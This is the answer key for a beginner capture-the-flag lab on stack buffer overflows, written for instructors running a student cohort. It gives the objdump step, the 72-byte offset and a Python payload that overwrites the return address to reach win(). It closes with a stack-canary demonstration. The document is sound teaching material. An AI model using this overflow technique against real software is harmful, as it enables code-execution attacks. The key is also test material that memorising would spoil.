# Day 6 Solution / Answer Key

1. Find `win()`'s address: `objdump -d overflow1 | grep '<win>:'`
2. Find the overflow offset (bytes of padding until the saved return address is reached) —
   either by binary search with increasing `A`s, or a cyclic pattern tool. Reference build:
   72 bytes.
3. Build and send the payload:
   ​```
   python3 -c "
   import struct, sys
   payload = b'A' * 72 + struct.pack('<Q', 0x00401176)  # replace with your build's win() address
   sys.stdout.buffer.write(payload)
   " | ./overflow1
   ​```
   or equivalently, run `python3 exploit.py | ./overflow1` after updating `WIN_ADDR` in
   `exploit.py` to match your build.
4. Expected output includes `You got code execution! Flag: NJACK{st4ck_sm4sh1ng_101}` even
   though `main()` never called `win()` directly.

**Before running this with a cohort:** recompile and re-verify on the exact environment
freshers will use (see `setup/environment.md`) — the offset and `win()` address are both
compiler/OS dependent and the numbers above are only valid for the reference build they were
derived on.

**Stretch demo:** recompile with `-fstack-protector` (drop `-fno-stack-protector`) and re-run
the same payload to show the canary catching it (`*** stack smashing detected ***`) — useful
for showing what the mitigation actually does without asking freshers to bypass it yet.
